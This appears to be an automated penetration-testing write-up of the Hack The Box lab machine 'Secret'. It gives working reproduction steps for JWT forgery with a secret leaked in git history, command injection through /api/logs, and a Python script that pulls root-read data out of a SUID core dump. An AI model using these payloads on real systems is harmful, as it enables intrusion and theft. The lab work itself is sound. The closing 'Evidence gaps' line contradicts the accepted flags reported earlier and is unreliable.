# Secret (HTB machine 408)

- **Difficulty** 44 (Easy), Linux
- **Started** 2026-11-27T11:59:59Z, IP `10.129.138.103`
- **ArTeX task** 129
- **User flag** `279150b33e2c028684e37739436d1842` — accepted
- **Root flag** `cdf5ed32d77a76f286c64c5916436a75` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.138.103`.
- ArTeX task `129`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as user dasith; admin JWT is forgeable using the TOKEN_SECRET leaked in the app's git history. (finding #258, `os_command_injection`)
  - **high** — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to /var/crash/_opt_count.1000.crash owned by dasith, leaking the root-read file's contents and yielding root.txt. (finding #259, `privilege_escalation_suid_coredump`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.103 (HTB "Secret", Linux), ports 22/80 open; app also answers on port 3000. (finding #258)
- Interface: GET /api/logs?file=<value>, handler in routes/private.js (authorization gate: userinfo.name.name == 'theadmin'). (finding #258)
- Vulnerable sink: const getLogs = git log --oneline ${file}; exec(getLogs, ...) — no quoting, no argument separation. (finding #258)
- Related weakness (same asset, enabling precondition): TOKEN_SECRET committed in .env; downloadable /download/files.zip ships the full local-web/ tree including .git, so commit 55fe756 ("first commit") and de0a46b ("added /downloads") both expose TOKEN_SECRET = <redacted>. The deployed working tree shows only TOKEN_SECRET = <redacted> (the "removed .env for security reasons" commit did not purge history). (finding #258)
- Duplicate check: no existing finding covers this defect; finding #259 covers the separate /opt/count SUID core-dump privesc reached from here. (finding #258)
- Host: HTB Secret, 10.129.138.103 (Ubuntu 20.04, kernel 5.4.0-89-generic). (finding #259)
- Binary: /opt/count (SUID root, /opt/count 17824 bytes, source /opt/code.c). (finding #259)
- Configuration enabler: kernel.core_pattern = | /usr/share/apport/apport %p %s %c %d %P %E, apport crash handling to /var/crash/. (finding #259)
- Principal: any local user able to execute /opt/count (here dasith, uid 1000). (finding #259)
- Related (delivery only, reported separately as #258): unauthenticated-then-forged-admin OS command injection in /api/logs. (finding #259)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #258 (high, `os_command_injection`) — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as user dasith; admin JWT is forgeable using the TOKEN_SECRET leaked in the app's git history.**
- **Enumeration / affected scope:** (1) Asset: 10.129.138.103 (HTB "Secret", Linux), ports 22/80 open; app also answers on port 3000. (2) Interface: GET /api/logs?file=<value>, handler in routes/private.js (authorization gate: userinfo.name.name == 'theadmin'). (3) Vulnerable sink: const getLogs = git log --oneline ${file}; exec(getLogs, ...) — no quoting, no argument separation. (4) Related weakness (same asset, enabling precondition): TOKEN_SECRET committed in .env; downloadable /download/files.zip ships the full local-web/ tree including .git, so commit 55fe756 ("first commit") and de0a46b ("added /downloads") both expose TOKEN_SECRET = <redacted>. The deployed working tree shows only TOKEN_SECRET = <redacted> (the "removed .env for security reasons" commit did not purge history). (5) Duplicate check: no existing finding covers this defect; finding #259 covers the separate /opt/count SUID core-dump privesc reached from here.
- **Attack path:** The "DUMB Docs" Express application at http://10.129.138.103 (nginx 1.18.0 in front of Node/Express on port 3000) exposes GET /api/logs, which reads the file query parameter and interpolates it directly into git log --oneline ${file} before calling child_process.exec(). Any authenticated request whose JWT carries the name theadmin reaches the handler, and shell metacharacters in file give arbitrary command execution as the web user dasith. Authentication is effectively free because TOKEN_SECRET is recoverable from the .git history bundled inside the publicly downloadable /download/files.zip.
- **Key reproduction steps:** (1) Confirm the app and API: curl -s http://10.129.138.103/api/ → {"message":{"message":"404 page not found",...}}; /api/user/register and /api/user/login exist. (2) Register a normal user (name must be ≥6 chars): curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"<password omitted>","email":"<password omitted>","password":"<password omitted>"}' http://10.129.138.103/api/user/register → {"user":"<password omitted>"} (3) Log in to get a valid JWT; confirm the name gate: with this token /api/priv returns {"role":{"role":"you are normal user","desc":"<password omitted>"}}, while /api/logs with a ; id payload likewise refuses (normal-user branch). (4) Download and extract the leaked source: curl -s -o files.zip http://10.129.138.103/download/files.zip && unzip -o files.zip -d src. In src/local-web, cat .env shows TOKEN_SECRET = <redacted>; git log --oneline --all lists 55fe756 first commit … e297a27 now we can view logs from server; git show 55fe756:.env (and de0a46b:.env) reveal the real secret gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE. (5) Forge an HS256 token whose payload is {"_id":"<any id>","name":"theadmin","email":"<any email>"} signed with that secret (PoC below). The same secret reproduces the signature of the real login token (verifies real: True), proving it is the deployed secret. (6) Use the forged token: (7) Read the user flag through the same injection: curl -s -G -H "auth-token: <redacted>" --data-urlencode "file=; cat /home/dasith/user.txt" http://10.129.138.103/api/logs → ...<hex omitted>.
- **Outcome / measured impact:** 1 of 1 command-injection payloads executed: file=; id; whoami; pwd; ls -la /home returned uid=1000(dasith) gid=1000(dasith) groups=1000(dasith), dasith, /home/dasith/local-web and the /home listing. 7 commands executed across 2 requests, all with returned stdout: id, whoami, pwd, ls -la /home, then cat /home/dasith/user.txt, find / -perm -4000 -type f, ls -la /opt. 1 of 1 target files read end to end: /home/dasith/user.txt → <hex omitted> (32 hex chars, the user flag). JWT forgery: 1 of 6 secret candidates verified the live login token — the working-tree value secret and its 4 quoting/whitespace variants all failed (False), while the value from git commit 55fe756/de0a46b verified (verifies real: True) and was accepted by /api/priv ({"creds":{"role":"admin",...}}) and /api/logs. Evidence basis: executed live against 10.129.138.103 on 2026-11-27. No HTTP request/response was bound to this finding (bindings: [], traffic version: 0; automatic binding was off), so all measurements come from captured terminal output recorded in the work trace (steps 59216, 59221, 59236, 59241, 59246, 59240, 59245) rather than from get_finding_traffic.

**Finding #259 (high, `privilege_escalation_suid_coredump`) — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to /var/crash/_opt_count.1000.crash owned by dasith, leaking the root-read file's contents and yielding root.txt.**
- **Enumeration / affected scope:** (1) Host: HTB Secret, 10.129.138.103 (Ubuntu 20.04, kernel 5.4.0-89-generic). (2) Binary: /opt/count (SUID root, /opt/count 17824 bytes, source /opt/code.c). (3) Configuration enabler: kernel.core_pattern = | /usr/share/apport/apport %p %s %c %d %P %E, apport crash handling to /var/crash/. (4) Principal: any local user able to execute /opt/count (here dasith, uid 1000). (5) Related (delivery only, reported separately as #258): unauthenticated-then-forged-admin OS command injection in /api/logs.
- **Attack path:** /opt/count is a SUID-root helper (mode -rwsr-xr-x, owner root) on HTB Secret (10.129.138.103, Ubuntu 20.04). It reads an attacker-chosen path as root, then voluntarily drops privileges with setuid(getuid()) and re-enables core dumping with prctl(PR_SET_DUMPABLE, 1). Because the host's core_pattern pipes crashes to apport ( | /usr/share/apport/apport ...), any user who crashes the process gets a core file owned by them, whose CoreDump field contains the root-read file contents from process memory. Crashing count after it has read /root/root.txt leaks the root flag.
- **Key reproduction steps:** (1) Confirm the SUID binary and that it reads root files as root: ls -la /opt/count # -rwsr-xr-x 1 root root 17824 ... /opt/count printf '/root/root.txt\n\n' | /opt/count # -> "Total characters = 33" (the -r-------- root file was opened) (2) Trigger a crash after count has read the target file, so apport writes a dasith-owned core: ( echo /root/root.txt; sleep 25 ) | /opt/count >/tmp/oc.txt 2>&1 & CP=$! kill -SEGV $CP ls -la /var/crash # -> -rw-r----- 1 dasith dasith ... _opt_count.1000.crash (3) Decode the CoreDump field (base64 → gzip) and extract the leaked string: python3 - <<'EOF' import base64, gzip, re lines = open("/var/crash/_opt_count.1000.crash","rb").read().decode("latin-1").splitlines() mi = [n for n,x in enumerate(lines) if x.strip()=="CoreDump: base64"][0] b64 = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=") segs = [x.strip() for x in lines[mi+1:] if x.strip() and set(x.strip()) <= b64] data = b"".join(base64.b64decode(s, validate=False) for s in segs) d = gzip.decompress(data) print(sorted(set(m.decode() for m in re.findall(rb"[0-9a-f]{32}", d)))) # -> ['<hex omitted>'] (= /root/root.txt)
- **Outcome / measured impact:** /opt/count /root/root.txt as dasith reported Total characters = 33 — proving the SUID binary opened the root-owned -r-------- file successfully (only root can read it). The apport crash file /var/crash/_opt_count.1000.crash was created 27935 bytes, owned dasith:dasith, mode -rw-r-----, while the root-owned baseline _opt_count.0.crash returned Permission denied to the same user — 1 of the 2 existing crash files was attacker-readable precisely because of the setuid(getuid()) drop. Decoding the crash file's CoreDump field (2 base64 segments → gzip → 380928-byte core) yielded exactly 1 unique 32-hex string: <hex omitted> (≈32 hex + \n = 33 bytes, matching count's reported character count). Basis: all of the above executed live against the target through the authenticated /api/logs command channel (recorded as command output, no HTTP request/response traffic auto-bound — see Evidence note).

### Privilege escalation

- **Finding #258 (high) — Authenticated OS command injection in /api/logs (file parameter passed unsanitized to git log --oneline ${file}) enables remote code execution as user dasith; admin JWT is forgeable using the TOKEN_SECRET leaked in the app's git history.:** The "DUMB Docs" Express application at http://10.129.138.103 (nginx 1.18.0 in front of Node/Express on port 3000) exposes GET /api/logs, which reads the file query parameter and interpolates it directly into git log --oneline ${file} before calling child_process.exec(). Any authenticated request whose JWT carries the name theadmin reaches the handler, and shell metacharacters in file give arbitrary command execution as the web user dasith. Authentication is effectively free because TOKEN_SECRET is recoverable from the .git history bundled inside the publicly downloadable /download/files.zip.
- **Finding #259 (high) — SUID-root /opt/count reads an arbitrary (root-only) file then setuid(getuid())+prctl(PR_SET_DUMPABLE,1) before crashing; apport writes the core to /var/crash/_opt_count.1000.crash owned by dasith, leaking the root-read file's contents and yielding root.txt.:** /opt/count is a SUID-root helper (mode -rwsr-xr-x, owner root) on HTB Secret (10.129.138.103, Ubuntu 20.04). It reads an attacker-chosen path as root, then voluntarily drops privileges with setuid(getuid()) and re-enables core dumping with prctl(PR_SET_DUMPABLE, 1). Because the host's core_pattern pipes crashes to apport ( | /usr/share/apport/apport ...), any user who crashes the process gets a core file owned by them, whose CoreDump field contains the root-read file contents from process memory. Crashing count after it has read /root/root.txt leaks the root flag.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 408).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=129` has status `done`, completed `2026-11-27T12:10:34.768571+00:00`.
- Findings recorded for this task: 2 (finding IDs #258, #259).

### Source references

- Queue entry: `notes/queue.json` (id 408, slug `secret-408`, state `solved`, retired `true`).
- Task record: `data/tasks/129/` (8417 files; task name `HTB Secret (10.129.138.103)`).
- Local ARTEX task DB findings: #258, #259.
- Captured transcripts: `data/transcripts/conv-259.jsonl`, `data/transcripts/conv-260.jsonl`, `data/transcripts/exp129-planner.jsonl`, `data/transcripts/exp129-worker-i1655.jsonl`, `data/transcripts/exp129-worker-i1661.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.138.103`.
- Historical ARTEX run log: `.work/logs/box-408.log` (main checkout).

### Evidence gaps

- At least one flag was recorded as `not found` / not accepted in the saved note metadata.
